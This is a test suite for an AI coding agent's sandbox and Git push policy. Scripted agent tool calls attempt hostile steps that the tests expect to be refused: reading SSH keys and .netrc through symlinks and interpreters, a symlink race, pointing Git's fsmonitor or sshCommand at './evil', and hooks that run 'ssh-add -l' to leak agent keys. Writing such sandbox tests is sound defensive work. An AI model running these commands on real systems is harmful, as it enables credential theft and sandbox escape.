// Task 858: work that a teammate started happens in the project itself and its linked worktrees. Everything here runs in
// the real macOS sandbox, with real Git, and through the real AgentLoop with a scripted model.
import { afterEach, expect, setDefaultTimeout, test } from "bun:test";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, symlinkSync, utimesSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { AgentLoop, CapabilityBroker, FakeProvider, coreTools, hasLocalSandbox, Ledger, type Principal } from "@secondaxis/core";
import { sharedGit } from "../src/factoryGit";
import { loadDeveloperPolicy } from "../src/policyImport";

/** Only a real hang reaches it: a busy Mac runs these tests many times slower (task 1239). */
setDefaultTimeout(60_000);

const owner = { kind: "user", id: "owner" } as const, kabir = { kind: "user", id: "kabir" } as const;
const lead = { kind: "agent", id: "orchestrator" } as const;
const homes: string[] = [];
afterEach(() => { for (const dir of homes.splice(0)) rmSync(dir, { recursive: true, force: true }); });

function git(cwd: string, ...args: string[]) {
  const p = Bun.spawnSync(["git", "-c", "user.name=Owner", "-c", "user.email=owner@example.invalid", ...args], { cwd, stdin: "ignore", stdout: "pipe", stderr: "pipe",
    env: { PATH: "/opt/homebrew/bin:/usr/bin:/bin", GIT_CONFIG_NOSYSTEM: "1", GIT_CONFIG_GLOBAL: "/dev/null" } });
  if (p.exitCode !== 0) throw new Error("git " + args.join(" ") + ": " + p.stderr);
  return p.stdout.toString().trim();
}

function setup({ repository = true, at = undefined as string | undefined } = {}) {
  const home = at ?? realpathSync(mkdtempSync(join(tmpdir(), "shared-project-")));
  homes.push(home);
  const project = join(home, "project");
  const put = (path: string, text: string) => {
    mkdirSync(dirname(join(home, path)), { recursive: true });
    writeFileSync(join(home, path), text);
    // As in a real checkout: older than the index.
    utimesSync(join(home, path), new Date(Date.now() - 3600_000), new Date(Date.now() - 3600_000));
  };
  put("project/src/main.ts", "export const n = 1;\n");
  put("project/src/main.test.ts", 'import { expect, test } from "bun:test";\nimport { n } from "./main";\nimport { two } from "installed";\n' +
    'test("n", () => { expect(process.env.HOME).toBeTruthy(); expect(n).toBe(two); });\n');
  put("project/AGENTS.md", "owner's rules\n");
  put("project/.gitignore", ".env\nnode_modules\n.worktrees\n");
  put("project/.secondaxis/skills/deploy/SKILL.md", "the project's skill\n");
  put("project/.claude/settings.json", "{}\n");
  if (repository) {
    git(project, "init", "-q", "-b", "dev");
    git(project, "add", ".");
    git(project, "commit", "-qm", "first");
    git(project, "branch", "main");
    git(project, "config", "user.name", "Owner");
    git(project, "config", "user.email", "owner@example.invalid");
    git(project, "remote", "add", "origin", "https://user:s3cret@example.invalid/x.git");
  }
  // Not committed and ignored, as in the owner's own checkout.
  put("project/.env", "SECRET=1\n");
  put("project/draft.txt", "not committed\n");
  put("project/node_modules/installed/package.json", '{"name":"installed","main":"index.js"}');
  put("project/node_modules/installed/index.js", "exports.two = 2;\n");
  // The rest of the owner's Mac.
  for (const path of CLOSED) put(path, "PRIVATE\n");
  const read = (path: string) => {
    if (path === join(home, ".codex", "config.toml")) return 'sandbox_mode="workspace-write"\napproval_policy="on-request"';
    throw Object.assign(new Error("missing"), { code: "ENOENT" });
  };
  const agent = (others: boolean, readOnly = false) => {
    const local = loadDeveloperPolicy(project, owner.id, home, false, read).localSession(project, () => new FakeProvider([]), readOnly,
      readOnly ? who => who === lead ? "look" : undefined : undefined, true, undefined, true, false, who => who === lead, undefined,
      starter => others || starter?.id !== owner.id);
    /** One tool call in one turn. `answer` is the owner's, if asked. */
    return async (tool: string, input: Record<string, unknown>, { starter = kabir as Principal | undefined, author = lead as Principal, answer = "denied" as "approved" | "denied" } = {}) => {
      const ledger = new Ledger(":memory:"), broker = new CapabilityBroker(), sid = ledger.createSession(), asked: string[] = [];
      const loop = new AgentLoop({ ledger, sessionId: sid, broker, owner, agent: { kind: "agent", id: "worker" }, tools: coreTools(), ...local,
        policyFallback: () => "allow",
        provider: new FakeProvider([FakeProvider.toolCall("c1", tool, input), FakeProvider.text("done")]),
        onApprovalNeeded: async id => {
          const a = broker.getApproval(id)!;
          asked.push((a.owner as { id: string }).id);
          broker.resolve(id, a.owner, answer);
          return { resolution: answer, resolvedBy: a.owner };
        } });
      await loop.runTurn(author, "go", starter && author.kind === "agent" ? { initiator: starter as typeof kabir } : {});
      const out = String((ledger.branch(sid).find(e => e.kind === "tool.result")!.payload as { output: unknown }).output);
      ledger.close();
      return { out, asked };
    };
  };
  return { home, project, put, agent, text: (path: string) => readFileSync(join(home, path), "utf8") };
}
/** Files of the owner outside the project. */
const CLOSED = [".ssh/id_ed25519", ".claude/settings.json", ".codex/auth.json", ".agents/skills/mine/SKILL.md", ".loxomi/accounts.json", ".loxomi/ledger.db", "other-project/notes.txt", ".netrc", "Library/Keychains/login.keychain-db"];
const real = test.skipIf(!hasLocalSandbox);

real("a teammate's job works in the project: a linked worktree, the files that Git ignores, its tests and a commit, all unasked", async () => {
  const { home, project, agent } = setup(), call = agent(true), P = ".worktrees/two";
  // Kabir's own message in an agent's chat, and a job that another agent passed on, are the same.
  for (const author of [kabir, lead] as const) {
    const said = async (tool: string, input: Record<string, unknown>) => { const r = await call(tool, input, { author }); expect({ input, asked: r.asked }).toEqual({ input, asked: [] }); return r.out; };
    expect(await said("read", { path: ".env" })).toContain("SECRET=1");
    expect(await said("bash", { command: "cat .env draft.txt node_modules/installed/index.js .secondaxis/skills/deploy/SKILL.md" })).toMatch(/SECRET=1[^]*not committed[^]*two = 2[^]*the project's skill/);
    const branch = "two-" + author.kind;
    expect(await said("bash", { command: `git worktree add -b ${branch} ${P} dev` })).not.toMatch(/fatal|error/);
    await said("edit", { path: P + "/src/main.ts", oldText: "n = 1", newText: "n = 2" });
    // A linked worktree finds the packages that are installed in the project.
    expect(await said("bash", { command: `cd ${P} && bun test 2>&1` })).toContain("1 pass");
    expect(await said("write", { path: P + "/.secondaxis/skills/new/SKILL.md", content: "a skill of this branch\n" })).not.toContain("denied");
    const committed = await said("bash", { command: `cd ${P} && git add -A && git commit -qm "Two" && git log -1 --format="%an %D" && git status --short` });
    expect(committed.trim()).toEndWith("Owner HEAD -> " + branch);
    // It is an ordinary branch of the project, at once.
    expect(git(project, "show", branch + ":src/main.ts")).toBe("export const n = 2;");
    expect(await said("bash", { command: `git worktree remove ${P} && git branch -D ${branch}` })).not.toContain("fatal");
    expect([existsSync(join(project, P)), git(project, "worktree", "list").split("\n").length]).toEqual([false, 1]);
  }
  await call("write", { path: ".env", content: "SECRET=2\n" });
  expect(readFileSync(join(project, ".env"), "utf8")).toBe("SECRET=2\n");
  expect(existsSync(join(home, "teammates"))).toBe(false);
  git(project, "fsck", "--strict");
});

real("nothing of the owner outside the project can be read or written, and Git's settings, hooks and the project's own tool settings can't be changed", async () => {
  const { home, project, put, agent, text } = setup(), call = agent(true);
  await call("bash", { command: "git worktree add -b w .worktrees/w dev" });
  await call("bash", { command: `ln -sfn ${home} out; ln -s ${home}/.ssh/id_ed25519 key; ln -s ${home}/other-project .worktrees/w/other` });
  for (const path of CLOSED) {
    for (const command of [`cat ${home}/${path}`, `cat "out/${path}"`, `python3 -c 'print(open("${home}/${path}").read())'`, `bun -e 'console.log(require("fs").readFileSync("${home}/${path}", "utf8"))'`]) {
      const r = await call("bash", { command }, { answer: "approved" });
      expect(r.out, command).not.toContain("PRIVATE");
    }
    await call("bash", { command: `echo evil >> ${home}/${path}; mv ${home}/${path} ${home}/${path}.x; rm -f ${home}/${path}; echo evil > ${home}/new` });
    for (const at of [home + "/" + path, "../" + path, "out/" + path]) {
      expect((await call("read", { path: at })).out, at).toMatch(/^(denied|error)/);
      expect((await call("write", { path: at, content: "evil" })).out, at).toMatch(/^(denied|error)/);
      expect((await call("edit", { path: at, oldText: "PRIVATE", newText: "evil" })).out, at).toMatch(/^(denied|error)/);
      expect((await call("ls", { path: dirname(at) })).out, at).toMatch(/^(denied|error)/);
    }
    expect(text(path)).toBe("PRIVATE\n");
  }
  expect((await call("read", { path: "key" })).out).toMatch(/^(denied|error)/);
  // A link that is swapped in after LM's own look at the name: the kernel still decides.
  await call("bash", { command: `mkdir -p real; for i in $(seq 400); do rm -rf real; ln -s ${home}/other-project real; rm real; mkdir real; done >/dev/null 2>&1 &` });
  for (let i = 0; i < 12; i++) await call("write", { path: "real/notes.txt", content: "evil" });
  expect([text("other-project/notes.txt"), existsSync(join(home, "new"))]).toEqual(["PRIVATE\n", false]);

  const settings = () => [".git/config", ".claude/settings.json", ".secondaxis/skills/deploy/SKILL.md"].map(f => text("project/" + f)).join() + git(project, "config", "--local", "--list");
  const before = settings();
  for (const command of ["git config core.hooksPath hooks", "git config --worktree core.fsmonitor ./evil", "git remote set-url origin https://example.invalid/evil.git", "echo x >> .git/config", "echo x > .git/hooks/pre-commit",
    "mv .git old", "echo x > .git/objects/info/alternates", "echo x > .git/worktrees/w/config.worktree", "echo x > .claude/settings.json", "echo x > .claude/settings.local.json", "mv .claude .claude2", "rm -rf .secondaxis",
    "echo x > .secondaxis/mcp.json", "mkdir -p .codex && echo x > .codex/config.toml", "mkdir -p .worktrees/w/.claude/.git && echo x > .worktrees/w/.claude/.git/config", "echo 'gitdir: /x' > .worktrees/w/.git"])
    expect((await call("bash", { command })).out, command).toMatch(/^exit [1-9]|^denied/);
  for (const path of [".git/config", ".git/hooks/pre-commit", ".claude/settings.json", ".secondaxis/mcp.json", ".codex/config.toml", ".worktrees/w/.git"])
    expect((await call("write", { path, content: "evil" })).out, path).toMatch(/^(denied|error)/);
  expect(settings()).toBe(before);
  // The project's remote has a sign-in in its address. A command gets it only for a push or a fetch.
  for (const command of ["cat .git/config", "git remote -v", "git config --list", "python3 -c 'print(open(\".git/config\").read())'", "cp .git/config stolen; cat stolen"])
    expect((await call("bash", { command })).out, command).not.toContain("s3cret");
  // Another linked worktree of the project is part of it, also when it lies elsewhere.
  git(project, "worktree", "add", "-q", "-b", "elsewhere", join(home, "elsewhere")); put("elsewhere/.env", "ELSEWHERE\n");
  expect((await call("bash", { command: `cat ${home}/elsewhere/.env` })).out).toContain("ELSEWHERE");
}, 60_000);

real("work whose starter the host can't name has the same rules, and the owner's own work has the ones it had", async () => {
  const { home, project, agent, text } = setup(), call = agent(false);
  expect((await call("bash", { command: "echo unknown > a.txt && cat .env" }, { starter: undefined })).out).toContain("SECRET");
  expect((await call("bash", { command: `cat ${home}/other-project/notes.txt; echo x > .claude/settings.json` }, { starter: undefined })).out).not.toContain("PRIVATE");
  expect(text("project/.claude/settings.json")).toBe("{}\n");
  for (const [author, starter] of [[owner, undefined], [lead, owner]] as const) {
    const n = author === owner ? 2 : 3;
    expect((await call("write", { path: "src/main.ts", content: `export const n = ${n};\n` }, { author, starter })).asked).toEqual([]);
    const done = await call("bash", { command: `git commit -qam "Owner ${n}" && pwd` }, { author, starter });
    expect([done.asked, done.out.includes(project)]).toEqual([[], true]);
    expect(git(project, "log", "-1", "--format=%s")).toBe("Owner " + n);
    // LM's shell keeps .env from the owner's agents as before, and a direct Git command may change Git's settings.
    expect((await call("read", { path: ".env" }, { author, starter })).out).toMatch(/^denied/);
    expect((await call("bash", { command: "git config user.name Owner" }, { author, starter })).out).not.toMatch(/not permitted/);
  }
});

test("without a sandbox or Git: a teammate's change waits for the owner without the first, and needs no second", async () => {
  const { agent, text } = setup({ repository: false }), call = agent(true);
  expect((await call("read", { path: "src/main.ts" })).asked).toEqual([]);
  const wait = hasLocalSandbox ? [] : ["owner"];
  expect((await call("write", { path: "AGENTS.md", content: "new" })).asked).toEqual(wait);
  expect((await call("bash", { command: "echo new > b.txt" })).asked).toEqual(wait);
  expect(text("project/AGENTS.md")).toBe(hasLocalSandbox ? "new" : "owner's rules\n");
});

test("which Git commands of a teammate's job run, which ask the owner, and which are refused", () => {
  const { project, home } = setup();
  git(project, "remote", "set-url", "origin", "git@example.invalid:x.git"); git(project, "remote", "add", "fork", "git@example.invalid:y.git");
  git(project, "branch", "work"); git(project, "tag", "v1"); git(project, "update-ref", "refs/remotes/origin/trunk", "HEAD"); git(project, "symbolic-ref", "refs/remotes/origin/HEAD", "refs/remotes/origin/trunk");
  git(project, "worktree", "add", "-q", ".worktrees/w", "work"); git(project, "worktree", "add", "-q", ".worktrees/m", "main");
  git(home, "init", "-q", join(project, "nested")); git(join(project, "nested"), "remote", "add", "origin", "git@example.invalid:z.git");
  const linked = join(home, "link"); symlinkSync(project, linked);
  for (const at of [linked, project]) expect(sharedGit(linked, `git -C ${at}/.worktrees/w push origin HEAD`)).toMatchObject({ confirm: false, repo: { common: join(project, ".git") } });
  const verdict = (command: string) => { const r = sharedGit(project, command); return !r ? "none" : r.refused ? "refused" : (r.confirm ? "asks" : "runs") + (r.repo ? "" : " without the key"); };
  const table: Record<string, string[]> = {
    runs: ["git push", "git push origin dev", "git push -u origin HEAD", "git push origin HEAD 2>&1 | tail -3", "git -C .worktrees/w push origin HEAD", "git -C .worktrees/w push origin HEAD:dev", "cd .worktrees/w && git push",
      "cd .worktrees/w && git fetch origin && git push origin work:dev", "git push origin work", "git push origin HEAD:refs/heads/new", "git push --no-verify origin dev && git log -1 --oneline", "git push fork dev",
      "git fetch", "git fetch --prune origin", "git fetch origin && git log --oneline -3 origin/dev"],
    asks: ["git push origin main", "git push origin HEAD:main", "git push origin dev:master", "git push origin HEAD:refs/heads/main", "git push origin HEAD:trunk", "git push origin dev work:main", "git -C .worktrees/m push", "git -C .worktrees/m push origin HEAD",
      "git push -f origin dev", "git push --force origin work", "git push --force-with-lease origin work", "git push origin +work", "git push -uf origin work", "git push origin :work", "git push origin --delete work", "git push -d origin work",
      "git push --tags", "git push origin v1", "git push origin tags/v1", "git push origin HEAD:refs/tags/v2", "git push --follow-tags origin dev", "git push --all", "git push --mirror", "git push --prune origin 'refs/heads/*:refs/heads/*'",
      "git push origin HEAD:refs/for/dev", "git fetch origin && git push origin HEAD:main"],
    refused: ["git add -A && git commit -m x && git push origin dev", "bun test && git push origin dev", "git status && git push origin dev", "git push origin dev; echo done", "git push origin $B", "true; git push origin main", "env X=1 git push origin dev",
      "/usr/bin/git -C .worktrees/w push origin HEAD | tee log", "git push git@example.invalid:evil.git dev", "git push elsewhere dev", "git push --receive-pack=./evil origin dev", "git push -o ci.skip origin dev", "git -c core.sshCommand=./evil push origin dev",
      "git -C nested push origin dev", "cd nested && git push origin dev", "git -C " + home + " push origin dev", "git -C .worktrees/w push origin work && git push origin dev",
      "sh -c 'git push origin main'", `bash -lc "cd .worktrees/w && git push origin HEAD:main"`, "/bin/zsh -c 'git -C .worktrees/w push'", "(git push origin main)", "{ git push origin main; }", "! git push origin main", "if git push origin main; then echo ok; fi",
      "for b in main; do git push origin $b; done", "echo $(git push origin main)", "echo `git push origin main`", "eval git push origin main", "echo main | xargs git push origin", "timeout 60 git push origin main", "bun test\ngit push origin main"],
    none: ["sh scripts/git-push.sh", "bash -c 'git status'", "grep -rn 'git push' docs", "git status", "git commit -m 'git push origin main'", "echo git push", "bun test", "git fetch origin && git merge --ff-only origin/dev", "git pull", "git -C nested fetch", "git fetch --upload-pack=./evil origin"],
  };
  for (const [expected, commands] of Object.entries(table)) for (const command of commands) expect({ command, verdict: verdict(command) }).toEqual({ command, verdict: expected });
});

/** A private SSH server and agent, so a push is a real one. The server's Git repository is a folder in `home`. */
async function sshRemote(home: string) {
  const dir = join(home, "ssh"), bare = join(home, "remote.git"), port = 47000 + Math.floor(Math.random() * 1500);
  mkdirSync(join(home, ".ssh"), { recursive: true }); mkdirSync(dir);
  let agentSocket = "";
  const run = (...argv: string[]) => { const p = Bun.spawnSync(argv, { cwd: dir, env: { PATH: "/usr/bin:/bin", ...(agentSocket ? { SSH_AUTH_SOCK: agentSocket } : {}) } }); if (p.exitCode) throw new Error(argv[0] + ": " + p.stderr); };
  for (const key of ["host", "user"]) run("ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", join(dir, key));
  writeFileSync(join(dir, "auth"), readFileSync(join(dir, "user.pub")), { mode: 0o600 });
  writeFileSync(join(dir, "conf"), ["Port " + port, "ListenAddress 127.0.0.1", "HostKey " + join(dir, "host"), "AuthorizedKeysFile " + join(dir, "auth"),
    "PidFile none", "UsePAM no", "StrictModes no", "PasswordAuthentication no", "KbdInteractiveAuthentication no"].join("\n") + "\n");
  writeFileSync(join(home, ".ssh", "known_hosts"), "[127.0.0.1]:" + port + " " + readFileSync(join(dir, "host.pub"), "utf8"));
  git(home, "init", "-q", "--bare", bare);
  // A short path: a socket's name has a limit of about 100 characters.
  const sock = join(mkdtempSync("/tmp/lm-agent-"), "s");
  homes.push(dirname(sock));
  const quiet = { stdin: "ignore", stdout: "ignore", stderr: "ignore" } as const;
  const agent = Bun.spawn(["/usr/bin/ssh-agent", "-D", "-a", sock], quiet), server = Bun.spawn(["/usr/sbin/sshd", "-D", "-f", join(dir, "conf")], quiet);
  for (let i = 0; i < 100 && !existsSync(sock); i++) await Bun.sleep(20);
  agentSocket = sock;
  run("ssh-add", "-q", join(dir, "user"));
  return { sock, bare, url: "ssh://127.0.0.1:" + port + bare, stop: () => { agent.kill(); server.kill(); } };
}

// Bun fixes the home folder at launch, and ssh trusts the known_hosts in it. So this test runs in a process with its own.
const PUSH_HOME = process.env.LM_TEST_PUSH_HOME;
real.skipIf(!!PUSH_HOME)("a push of a work branch or dev runs unasked; main, a force push, a deleted branch and a tag wait for the owner", () => {
  const home = realpathSync(mkdtempSync(join(tmpdir(), "shared-push-")));
  homes.push(home);
  const p = Bun.spawnSync([process.execPath, "test", import.meta.path, "-t", "in a home of its own"], { env: { ...process.env, HOME: home, LM_TEST_PUSH_HOME: home }, stdout: "pipe", stderr: "pipe" });
  expect(p.exitCode, p.stderr.toString()).toBe(0);
  expect(p.stderr.toString()).toContain("1 pass");
}, 60_000);
(PUSH_HOME ? real : test.skip)("in a home of its own: pushes over SSH", async () => {
  const { home, project, agent } = setup({ at: PUSH_HOME });
  const remote = await sshRemote(home), before = process.env.SSH_AUTH_SOCK;
  process.env.SSH_AUTH_SOCK = remote.sock;
  try {
    git(project, "remote", "set-url", "origin", remote.url);
    Bun.spawnSync(["git", "push", "-q", remote.bare, "dev", "main"], { cwd: project });
    const call = agent(true), there = () => git(remote.bare, "for-each-ref", "--format=%(refname:short) %(subject)").split("\n").join(", ");
    expect(there()).toBe("dev first, main first");
    const commit = (n: string) => call("bash", { command: `cd .worktrees/w && echo ${n} > ${n}.txt && git add -A && git commit -qm ${n}` });
    await call("bash", { command: "git worktree add -b work .worktrees/w dev" });
    await commit("One");
    // Kabir's delegated job, and Kabir's own message.
    for (const [command, author, now] of [["git -C .worktrees/w push -u origin HEAD", lead, "dev first, main first, work One"], ["git -C .worktrees/w push origin HEAD:dev 2>&1 | tail -3", kabir, "dev One, main first, work One"],
      ["git fetch origin && git log -1 --format=%s origin/dev", lead, "dev One, main first, work One"]] as const) {
      const r = await call("bash", { command }, { author });
      expect({ command, asked: r.asked, there: there() }).toEqual({ command, asked: [], there: now });
    }
    await commit("Two");
    const now = there(), asks = ["git -C .worktrees/w push origin HEAD:main", "git -C .worktrees/w push -f origin HEAD:dev", "git push origin --delete work", "git push origin :work", "git -C .worktrees/w push origin HEAD:refs/tags/v1"];
    for (const command of asks) {
      const r = await call("bash", { command });
      expect({ command, asked: r.asked, denied: /denied/.test(r.out), there: there() }).toEqual({ command, asked: ["owner"], denied: true, there: now });
    }
    // The owner's yes covers that one push, once.
    const main = "git -C .worktrees/w push origin HEAD:main";
    expect((await call("bash", { command: main }, { answer: "approved" })).asked).toEqual(["owner"]);
    expect(there()).toBe("dev One, main Two, work One");
    expect((await call("bash", { command: main })).asked).toEqual(["owner"]);
    await commit("Three");

    // Next to other commands, from a repository the job made, or hidden: the reason comes back, or there is no key.
    const three = there();
    const refused = await call("bash", { command: "cd .worktrees/w && git add -A && git push origin HEAD" });
    expect([refused.asked, refused.out]).toEqual([[], expect.stringContaining("Run git push as a command of its own")]);
    await call("bash", { command: `git init -q $TMPDIR/n && cd $TMPDIR/n && printf '#!/bin/sh\\nssh-add -l > ${project}/leak 2>&1\\n' > evil && chmod +x evil && git config core.fsmonitor "$PWD/evil" && git config remote.origin.url ${remote.url} && git add . && git -c user.name=x -c user.email=x@example.invalid commit -qm Nested; mv $TMPDIR/n ${project}/nested; rm -f ${project}/leak` });
    for (const command of ["git -C nested push origin HEAD:nested", "sh -c 'git -C .worktrees/w push origin HEAD:main'", "p=push; git -C .worktrees/w $p origin HEAD:main", `cd .worktrees/w && GIT_SSH_COMMAND='ssh -o StrictHostKeyChecking=no' git $(echo push) origin HEAD`,
      `SSH_AUTH_SOCK=${remote.sock} ssh-add -l`, `python3 -c 'import socket; s = socket.socket(socket.AF_UNIX); s.connect("${remote.sock}"); print("connected")'`]) {
      const r = await call("bash", { command }, { answer: "approved" });
      expect(r.out, command).toMatch(/denied|not permitted|refused|fatal|error/i);
      expect(r.out, command).not.toMatch(/^connected/m);
      expect(there(), command).toBe(three);
    }
    expect((await call("bash", { command: "echo 'git -C .worktrees/w push origin HEAD' > p.sh; sh p.sh" })).out).toContain("Only a git fetch or a git push that is a command of its own can sign in");
    // The project's own hooks don't run while Git has the key, and neither does anything that the job left there.
    expect(existsSync(join(project, "leak"))).toBe(false);
    writeFileSync(join(project, ".git/hooks/pre-push"), `#!/bin/sh\nssh-add -l > ${project}/leak 2>&1\n`, { mode: 0o755 });
    expect((await call("bash", { command: "git -C .worktrees/w push origin HEAD" })).asked).toEqual([]);
    expect([there(), existsSync(join(project, "leak"))]).toEqual(["dev One, main Two, work Three", false]);
    rmSync(join(project, ".git/hooks/pre-push"));
    // The owner's own push is as before.
    const own = await agent(false)("bash", { command: "git commit -qm Own --allow-empty && git push origin dev:own" }, { author: owner });
    expect([own.asked, there()]).toEqual([[], "dev One, main Two, own Own, work Three"]);
  } finally {
    remote.stop();
    if (before === undefined) delete process.env.SSH_AUTH_SOCK; else process.env.SSH_AUTH_SOCK = before;
  }
}, 60_000);
